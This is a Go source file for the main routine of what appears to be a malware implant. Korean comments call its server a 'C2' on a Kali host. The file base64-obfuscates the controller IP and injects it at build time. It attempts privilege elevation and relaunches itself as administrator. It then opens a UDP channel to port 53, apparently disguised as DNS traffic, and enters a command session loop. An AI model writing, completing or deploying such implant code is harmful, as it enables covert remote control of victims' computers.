package main

import (
	"encoding/base64"
	"flag"
	"log"
	"net"

	"rhkwp/protocol"
)

const quicPort = 443

// C2 주소: 빌드 시 -ldflags "-X main.defaultServer=<base64>" 로 주입 (기본 192.168.204.128)
var defaultServer = "MTkyLjE2OC4yMDQuMTI4"

func serverAddr(v string) string {
	if b, err := base64.StdEncoding.DecodeString(v); err == nil {
		return string(b)
	}
	return v
}

func main() {
	remote := flag.String("server", serverAddr(defaultServer), "kali C2 주소")
	retried := flag.Bool("elevated", false, "내부용: 재실행 루프 방지")
	flag.Parse()
	if needsElevation(isElevated(), *retried) {
		if err := elevate(); err != nil {
			log.Printf("elevation failed, continuing unelevated: %v", err)
		} else {
			return // 관리자 인스턴스가 이어받음
		}
	}
	ip := net.ParseIP(*remote)
	if ip == nil {
		log.Fatalf("bad server ip: %s", *remote)
	}
	uc, err := net.DialUDP("udp4", nil, &net.UDPAddr{IP: ip, Port: 53})
	if err != nil {
		log.Fatal(err)
	}
	c := &client{conn: uc, host: ip, defrag: protocol.NewDefrag()}
	if err := c.hello(); err != nil {
		log.Fatal(err)
	}
	log.Printf("session %04x established", c.sid)
	if err := c.loop(); err != nil {
		log.Fatal(err)
	}
}
